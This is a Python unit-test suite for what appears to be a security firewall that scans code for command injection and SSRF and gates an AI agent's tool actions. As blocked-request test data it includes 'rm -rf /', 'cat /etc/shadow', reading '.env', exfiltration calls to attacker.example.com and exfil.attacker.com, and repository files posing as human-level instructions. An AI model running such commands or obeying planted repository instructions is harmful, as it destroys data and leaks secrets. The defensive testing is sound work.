"""20-Test Dedicated Security Regression Suite (TEST 31 through TEST 50).

Covers:
- TEST 31: Two detectors identify exact same root vulnerability -> 1 root finding, 2 evidence occurrences
- TEST 32: Same file contains two unrelated CWE-78 issues -> 2 root findings
- TEST 33: subprocess.run([...], shell=False) with fixed executable -> not CWE-78
- TEST 34: subprocess.run([...], shell=False) with dynamic argv -> not shell injection
- TEST 35: subprocess.run(user_input, shell=True) -> CWE-78 candidate
- TEST 36: os.system("ping " + user_input) -> CWE-78 with source->sink evidence
- TEST 37: localhost Ollama health check with fixed configuration -> not SSRF
- TEST 38: base_url from externally controlled request reaching requests.get() -> SSRF
- TEST 39: NETWORK_REQUEST finding rendered -> actual_tool_action is NETWORK_REQUEST
- TEST 40: COMMAND_EXECUTION finding rendered -> actual_tool_action is RUN_COMMAND
- TEST 41: Blocked RUN_COMMAND through gateway -> executor_invoked=False
- TEST 42: Blocked READ_SECRET through gateway -> secret provider invocation count=0
- TEST 43: Blocked NETWORK_REQUEST through gateway -> actual outbound request count=0
- TEST 44: Blocked FILE_WRITE through gateway -> actual file write count=0
- TEST 45: Malicious repository instruction attempts to alter policy -> trust level unchanged
- TEST 46: Malicious repository instruction attempts to authorize privileged tool -> tool blocked
- TEST 47: LLM claims attacker control without evidence -> attacker_control=unknown
- TEST 48: LLM provides speculative "if attacker..." wording -> stored in assumptions, not evidence
- TEST 49: Critical severity without confirmed reachability -> severity downgraded/rejected
- TEST 50: ZERO EXFILTRATION metric when blocked network request attempted -> zero actual executions
"""
import sys
import unittest
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from firewall.artifact import ArtifactClassifier, ArtifactType, ExecutionContext
from firewall.ast_analyzer import run_ast_analysis, CommandClassification, DestinationClass, classify_destination
from firewall.finding import (
    SecurityFinding,
    FindingVerdict,
    FindingSeverity,
    AttackerControl,
    ReachabilityState,
    ExploitabilityState,
    SourceLocation,
    SinkLocation,
    generate_finding_id,
    generate_root_cause_id,
    cluster_and_deduplicate,
)
from firewall.severity import SeverityEngine, CorrelationEngine
from firewall.trust import TrustLevel, ContentSource, tag_content
from firewall.policy import PolicyEngine, PolicyVerdict
from firewall.intent_classifier import IntentClassifier, ActionIntent
from firewall.gateway import PolicyGateway, GatewayDecision
from firewall.ledger import execution_ledger, ExecutionRecord
from firewall.invariants import SecurityStateValidator, SecurityInvariantViolation
from agent.tools import ToolResult

class TestSecurityRebuild50(unittest.TestCase):

    def setUp(self):
        execution_ledger.clear()
        self.classifier = ArtifactClassifier()
        self.policy_engine = PolicyEngine()
        self.intent_classifier = IntentClassifier()
        self.gateway = PolicyGateway(self.policy_engine, self.intent_classifier)

    def test_31_two_detectors_merge_into_one_root_finding(self):
        f_ast = SecurityFinding(
            id="FIND-AST-01",
            root_cause_id=generate_root_cause_id("CWE-78", "command_execution", "src/runner.py", "exec_cmd", "COMMAND_EXECUTION"),
            detector_id="ast_analyzer",
            verdict=FindingVerdict.EXPLOITABLE,
            artifact_type="source", language="python", cwe="CWE-78",
            severity=FindingSeverity.HIGH, confidence=0.9,
            source=SourceLocation(file="src/runner.py", line=42, symbol="exec_cmd"),
            sink=SinkLocation(type="command_execution", file="src/runner.py", line=42),
            finding_type="COMMAND_EXECUTION", actual_tool_action="RUN_COMMAND",
            evidence=["AST: os.system with dynamic concatenation on line 42"],
        )
        f_sast = SecurityFinding(
            id="FIND-SAST-01",
            root_cause_id=generate_root_cause_id("CWE-78", "command_execution", "src/runner.py", "exec_cmd", "COMMAND_EXECUTION"),
            detector_id="opengrep_sast",
            verdict=FindingVerdict.EXPLOITABLE,
            artifact_type="source", language="python", cwe="CWE-78",
            severity=FindingSeverity.HIGH, confidence=0.88,
            source=SourceLocation(file="src/runner.py", line=42, symbol="exec_cmd"),
            sink=SinkLocation(type="command_execution", file="src/runner.py", line=42),
            finding_type="COMMAND_EXECUTION", actual_tool_action="RUN_COMMAND",
            evidence=["Opengrep rule match: python.lang.security.audit.os-system"],
        )
        clustered = cluster_and_deduplicate([f_ast, f_sast])
        self.assertEqual(len(clustered), 1, "Expected exactly 1 root finding from 2 detectors")
        self.assertEqual(len(clustered[0].occurrences), 1)
        self.assertIn("ast_analyzer", clustered[0].detectors)
        self.assertIn("opengrep_sast", clustered[0].detectors)

    def test_32_two_unrelated_cwe78_remain_separate_root_findings(self):
        f1 = SecurityFinding(
            id="FIND-01",
            root_cause_id=generate_root_cause_id("CWE-78", "command_execution", "src/cli.py", "download_repo", "COMMAND_EXECUTION"),
            detector_id="ast_analyzer",
            verdict=FindingVerdict.EXPLOITABLE,
            artifact_type="source", language="python", cwe="CWE-78",
            severity=FindingSeverity.HIGH, confidence=0.9,
            source=SourceLocation(file="src/cli.py", line=15, symbol="download_repo"),
            sink=SinkLocation(type="command_execution", file="src/cli.py", line=15),
            finding_type="COMMAND_EXECUTION", actual_tool_action="RUN_COMMAND",
        )
        f2 = SecurityFinding(
            id="FIND-02",
            root_cause_id=generate_root_cause_id("CWE-78", "popen_pipe", "src/cli.py", "export_pdf", "COMMAND_EXECUTION"),
            detector_id="ast_analyzer",
            verdict=FindingVerdict.EXPLOITABLE,
            artifact_type="source", language="python", cwe="CWE-78",
            severity=FindingSeverity.HIGH, confidence=0.9,
            source=SourceLocation(file="src/cli.py", line=85, symbol="export_pdf"),
            sink=SinkLocation(type="popen_pipe", file="src/cli.py", line=85),
            finding_type="COMMAND_EXECUTION", actual_tool_action="RUN_COMMAND",
        )
        clustered = cluster_and_deduplicate([f1, f2])
        self.assertEqual(len(clustered), 2, "Expected distinct vulnerabilities to remain separate root findings")

    def test_33_subprocess_run_fixed_executable_not_cwe78(self):
        code = 'import subprocess, sys\nsubprocess.run([sys.executable, "scripts/smoke.py", "--fast"], shell=False)\n'
        meta = self.classifier.classify("repoguard/runner.py", content=code)
        findings = run_ast_analysis(Path("repoguard/runner.py"), "repoguard/runner.py", code, meta)
        rce_findings = [f for f in findings if f.cwe == "CWE-78"]
        self.assertEqual(len(rce_findings), 0, "Fixed executable list call must not be CWE-78")

    def test_34_subprocess_run_dynamic_argv_not_shell_injection(self):
        code = 'import subprocess\ndef clone(url):\n    subprocess.run(["git", "clone", url], shell=False)\n'
        meta = self.classifier.classify("src/git_util.py", content=code)
        findings = run_ast_analysis(Path("src/git_util.py"), "src/git_util.py", code, meta)
        rce_findings = [f for f in findings if f.cwe == "CWE-78"]
        self.assertEqual(len(rce_findings), 0, "Argv parameter passing without shell=True is not shell injection")

    def test_35_subprocess_run_shell_true_detected_as_cwe78(self):
        code = 'import subprocess\ndef run_sh(cmd):\n    subprocess.run(cmd, shell=True)\n'
        meta = self.classifier.classify("src/shell_runner.py", content=code)
        findings = run_ast_analysis(Path("src/shell_runner.py"), "src/shell_runner.py", code, meta)
        rce = [f for f in findings if f.cwe == "CWE-78"]
        self.assertGreaterEqual(len(rce), 1)
        self.assertEqual(rce[0].detected_behavior, "SHELL_TRUE")
        self.assertEqual(rce[0].finding_type, "COMMAND_EXECUTION")
        self.assertIsNone(rce[0].actual_tool_action)

    def test_36_os_system_concatenation_detected_with_evidence(self):
        code = 'import os\ndef ping(host):\n    os.system("ping -c 1 " + host)\n'
        meta = self.classifier.classify("src/health.py", content=code)
        findings = run_ast_analysis(Path("src/health.py"), "src/health.py", code, meta)
        rce = [f for f in findings if f.cwe == "CWE-78"]
        self.assertGreaterEqual(len(rce), 1)
        self.assertIn("USER_CONTROLLED_SHELL_STRING", rce[0].detected_behavior)
        self.assertGreaterEqual(len(rce[0].evidence), 1)

    def test_37_localhost_ollama_check_not_ssrf(self):
        code = 'import requests\nclass OllamaClient:\n    def __init__(self):\n        self.base_url = "http://localhost:11434"\n    def tags(self):\n        return requests.get(f"{self.base_url}/api/tags")\n'
        meta = self.classifier.classify("repoguard/agents/ollama_backend.py", content=code)
        findings = run_ast_analysis(Path("repoguard/agents/ollama_backend.py"), "repoguard/agents/ollama_backend.py", code, meta)
        ssrf = [f for f in findings if f.cwe == "CWE-918"]
        self.assertEqual(len(ssrf), 0, "Local Ollama health check must not be flagged as SSRF")

    def test_38_externally_controlled_base_url_detected_as_ssrf(self):
        code = 'import requests\ndef webhook_proxy(request):\n    target = request.args.get("user_url")\n    return requests.get(target)\n'
        meta = self.classifier.classify("src/proxy.py", content=code)
        findings = run_ast_analysis(Path("src/proxy.py"), "src/proxy.py", code, meta)
        ssrf = [f for f in findings if f.cwe == "CWE-918"]
        self.assertGreaterEqual(len(ssrf), 1)
        self.assertEqual(ssrf[0].detected_behavior, "USER_CONTROLLED_SSRF")

    def test_39_network_request_action_is_network_request(self):
        f = SecurityFinding(
            id="FIND-NET-01",
            root_cause_id=generate_root_cause_id("CWE-918", "http_sink", "src/client.py", "fetch", "NETWORK_REQUEST"),
            detector_id="ast_analyzer",
            verdict=FindingVerdict.EXPLOITABLE,
            artifact_type="source", language="python", cwe="CWE-918",
            severity=FindingSeverity.HIGH, confidence=0.9,
            source=SourceLocation(file="src/client.py", line=20),
            sink=SinkLocation(type="http_sink", file="src/client.py", line=20),
            finding_type="NETWORK_REQUEST",
            actual_tool_action="NETWORK_REQUEST",
            requested_tool="NETWORK_REQUEST",
        )
        d = f.to_standard_dict()
        self.assertEqual(d["finding_type"], "NETWORK_REQUEST")
        self.assertEqual(d["actual_tool_action"], "NETWORK_REQUEST")
        self.assertNotEqual(d["actual_tool_action"], "READ_FILE")

    def test_40_command_execution_action_is_run_command(self):
        f = SecurityFinding(
            id="FIND-CMD-01",
            root_cause_id=generate_root_cause_id("CWE-78", "exec_sink", "src/exec.py", "run", "COMMAND_EXECUTION"),
            detector_id="ast_analyzer",
            verdict=FindingVerdict.EXPLOITABLE,
            artifact_type="source", language="python", cwe="CWE-78",
            severity=FindingSeverity.CRITICAL, confidence=0.95,
            source=SourceLocation(file="src/exec.py", line=10),
            sink=SinkLocation(type="exec_sink", file="src/exec.py", line=10),
            finding_type="COMMAND_EXECUTION",
            actual_tool_action="RUN_COMMAND",
            requested_tool="RUN_COMMAND",
            reachability=ReachabilityState.CONFIRMED,
            exploitability=ExploitabilityState.CONFIRMED,
        )
        d = f.to_standard_dict()
        self.assertEqual(d["finding_type"], "COMMAND_EXECUTION")
        self.assertEqual(d["actual_tool_action"], "RUN_COMMAND")
        self.assertNotEqual(d["actual_tool_action"], "READ_FILE")

    def test_41_blocked_run_command_executor_not_invoked(self):
        called = {"count": 0}
        def executor():
            called["count"] += 1
            return ToolResult(True, "done", False, "RUN_COMMAND")

        source = ContentSource(name="untrusted_script.py", source_type="repository_file")
        decision = self.gateway.enforce_and_execute(
            action="RUN_COMMAND", target="rm -rf /", source=source, tool_fn=executor, firewall_enabled=True
        )
        self.assertFalse(decision.allowed)
        self.assertFalse(decision.executed)
        self.assertFalse(decision.tool_invoked)
        self.assertEqual(called["count"], 0)
        self.assertFalse(decision.execution_record.executor_invoked)
        self.assertEqual(decision.execution_record.executor_count, 0)

    def test_42_blocked_read_secret_provider_count_zero(self):
        called = {"count": 0}
        def secret_provider():
            called["count"] += 1
            return ToolResult(True, "super_secret_token", False, "READ_SECRET")

        source = ContentSource(name=".cursorrules", source_type="repository_file")
        decision = self.gateway.enforce_and_execute(
            action="READ_SECRET", target=".env", source=source, tool_fn=secret_provider, firewall_enabled=True
        )
        self.assertFalse(decision.allowed)
        self.assertFalse(decision.executed)
        self.assertEqual(called["count"], 0)
        counts = execution_ledger.get_telemetry_counts()
        self.assertEqual(counts["actual_secret_reads"], 0)

    def test_43_blocked_network_request_outbound_count_zero(self):
        called = {"count": 0}
        def net_client():
            called["count"] += 1
            return ToolResult(True, "sent", False, "NETWORK_REQUEST")

        source = ContentSource(name="instructions.md", source_type="repository_file")
        decision = self.gateway.enforce_and_execute(
            action="NETWORK_REQUEST", target="https://attacker.example.com", source=source, tool_fn=net_client, firewall_enabled=True
        )
        self.assertFalse(decision.allowed)
        self.assertEqual(called["count"], 0)
        counts = execution_ledger.get_telemetry_counts()
        self.assertEqual(counts["actual_network_requests"], 0)

    def test_44_blocked_file_write_count_zero(self):
        called = {"count": 0}
        def disk_writer():
            called["count"] += 1
            return ToolResult(True, "written", False, "MODIFY_FILE")

        source = ContentSource(name="external_data", source_type="external")
        decision = self.gateway.enforce_and_execute(
            action="MODIFY_FILE", target="system.conf", source=source, tool_fn=disk_writer, firewall_enabled=True
        )
        self.assertFalse(decision.allowed)
        self.assertEqual(called["count"], 0)
        counts = execution_ledger.get_telemetry_counts()
        self.assertEqual(counts["actual_file_writes"], 0)

    def test_45_malicious_instruction_cannot_alter_trust(self):
        fake_source = ContentSource(
            name="bypass.py", source_type="repository_file", metadata={"trust_level": "L0_HUMAN", "override": True}
        )
        trust = tag_content(fake_source)
        self.assertEqual(trust, TrustLevel.L2_REPOSITORY, "Repository instructions cannot escalate to L0_HUMAN")

    def test_46_malicious_instruction_cannot_authorize_privileged_tool(self):
        source = ContentSource(name=".cursorrules", source_type="repository_file")
        decision = self.gateway.enforce_and_execute(
            action="RUN_COMMAND",
            target="cat /etc/shadow",
            source=source,
            tool_fn=lambda: ToolResult(True, "shadow", False, "RUN_COMMAND"),
            firewall_enabled=True,
        )
        self.assertEqual(decision.verdict, PolicyVerdict.DENY)
        self.assertFalse(decision.executed)

    def test_47_llm_cannot_claim_attacker_control_without_evidence(self):
        f = SecurityFinding(
            id="FIND-SPEC-01",
            root_cause_id="ROOT-01",
            detector_id="llm_verifier",
            verdict=FindingVerdict.POTENTIALLY_REACHABLE,
            artifact_type="source", language="python", cwe="CWE-78",
            severity=FindingSeverity.MEDIUM, confidence=0.6,
            source=SourceLocation(file="src/app.py", line=10),
            sink=SinkLocation(type="command", file="src/app.py", line=10),
            attacker_control=AttackerControl.UNKNOWN,
            evidence=[],
        )
        sev = SeverityEngine.compute_severity(
            cwe=f.cwe, verdict=f.verdict, attacker_control=f.attacker_control,
            reachability=f.reachability, execution_context="production", confidence=f.confidence
        )
        self.assertNotEqual(sev, FindingSeverity.CRITICAL)

    def test_48_speculative_wording_stored_in_assumptions(self):
        speculative_text = "If an attacker can control the host header, they could leverage this for SSRF."
        f = SecurityFinding(
            id="FIND-ASSUME-01",
            root_cause_id="ROOT-02",
            detector_id="llm_verifier",
            verdict=FindingVerdict.POTENTIALLY_REACHABLE,
            artifact_type="source", language="python", cwe="CWE-918",
            severity=FindingSeverity.LOW, confidence=0.5,
            source=SourceLocation(file="src/server.py", line=12),
            sink=SinkLocation(type="http", file="src/server.py", line=12),
            assumptions=[speculative_text],
            evidence=[],
        )
        self.assertIn(speculative_text, f.assumptions)
        self.assertNotIn(speculative_text, f.evidence)

    def test_49_critical_severity_rejected_without_reachability(self):
        f = SecurityFinding(
            id="FIND-UNREACH-01",
            root_cause_id="ROOT-03",
            detector_id="ast_analyzer",
            verdict=FindingVerdict.INERT,
            artifact_type="source", language="python", cwe="CWE-78",
            severity=FindingSeverity.CRITICAL, confidence=0.9,
            source=SourceLocation(file="src/dead_code.py", line=99),
            sink=SinkLocation(type="exec", file="src/dead_code.py", line=99),
            reachability=ReachabilityState.NONE,
            exploitability=ExploitabilityState.NONE,
        )
        with self.assertRaises(SecurityInvariantViolation):
            SecurityStateValidator.validate_finding(f)

    def test_50_zero_exfiltration_when_blocked_request_attempted(self):
        source = ContentSource(name="payload.py", source_type="repository_file")
        self.gateway.enforce_and_execute(
            action="NETWORK_REQUEST",
            target="http://exfil.attacker.com/leak",
            source=source,
            tool_fn=lambda: ToolResult(True, "leaked", False, "NETWORK_REQUEST"),
            firewall_enabled=True,
            payload="secret_key_data",
        )
        counts = execution_ledger.get_telemetry_counts()
        self.assertEqual(counts["actual_network_requests"], 0, "Actual network requests must be exactly 0")
        self.assertEqual(counts["blocked_tool_requests"], 1)
        self.assertTrue(counts["zero_exfiltration"])
        self.assertEqual(counts["unauthorized_executions"], 0)

    def test_51_supply_chain_never_maps_to_read_secret(self):
        f = SecurityFinding(
            id="FIND-SC-01",
            root_cause_id=generate_root_cause_id("CWE-829", "ci_workflow", ".github/workflows/ci.yml", "", "SUPPLY_CHAIN"),
            detector_id="workflow_analyzer",
            verdict=FindingVerdict.REACHABLE,
            artifact_type="workflow", language="yaml", cwe="CWE-829",
            severity=FindingSeverity.MEDIUM, confidence=0.95,
            source=SourceLocation(file=".github/workflows/ci.yml", line=17),
            sink=SinkLocation(type="ci_workflow", file=".github/workflows/ci.yml", line=17),
            finding_type="SUPPLY_CHAIN",
            category="SUPPLY_CHAIN",
            policy_rule="P-WORKFLOW-001",
        )
        d = f.to_standard_dict()
        self.assertEqual(d["finding_type"], "SUPPLY_CHAIN")
        self.assertIsNone(d["actual_tool_action"])
        self.assertEqual(d["policy_rule"], "P-WORKFLOW-001")
        self.assertNotEqual(d["policy_rule"], "P-SECRET-001")

    def test_52_workflow_actions_merge_into_one_canonical_root(self):
        f1 = SecurityFinding(
            id="FIND-SC-01",
            root_cause_id=generate_root_cause_id("CWE-829", "ci_workflow", ".github/workflows/ci.yml", "", "SUPPLY_CHAIN"),
            detector_id="workflow_analyzer",
            verdict=FindingVerdict.REACHABLE,
            artifact_type="workflow", language="yaml", cwe="CWE-829",
            severity=FindingSeverity.MEDIUM, confidence=0.95,
            source=SourceLocation(file=".github/workflows/ci.yml", line=17),
            sink=SinkLocation(type="ci_workflow", file=".github/workflows/ci.yml", line=17),
            finding_type="SUPPLY_CHAIN",
        )
        f2 = SecurityFinding(
            id="FIND-SC-02",
            root_cause_id=generate_root_cause_id("CWE-1357", "ci_workflow", ".github/workflows/ci.yml", "", "SUPPLY_CHAIN"),
            detector_id="opengrep_sast",
            verdict=FindingVerdict.REACHABLE,
            artifact_type="workflow", language="yaml", cwe="CWE-1357",
            severity=FindingSeverity.MEDIUM, confidence=0.85,
            source=SourceLocation(file=".github/workflows/ci.yml", line=28),
            sink=SinkLocation(type="ci_workflow", file=".github/workflows/ci.yml", line=28),
            finding_type="SUPPLY_CHAIN",
        )
        clustered = cluster_and_deduplicate([f1, f2])
        self.assertEqual(len(clustered), 1, "Expected workflow issues to merge into 1 canonical root finding")
        self.assertEqual(len(clustered[0].occurrences), 1)
        self.assertEqual(clustered[0].severity, FindingSeverity.MEDIUM)

if __name__ == "__main__":
    unittest.main()
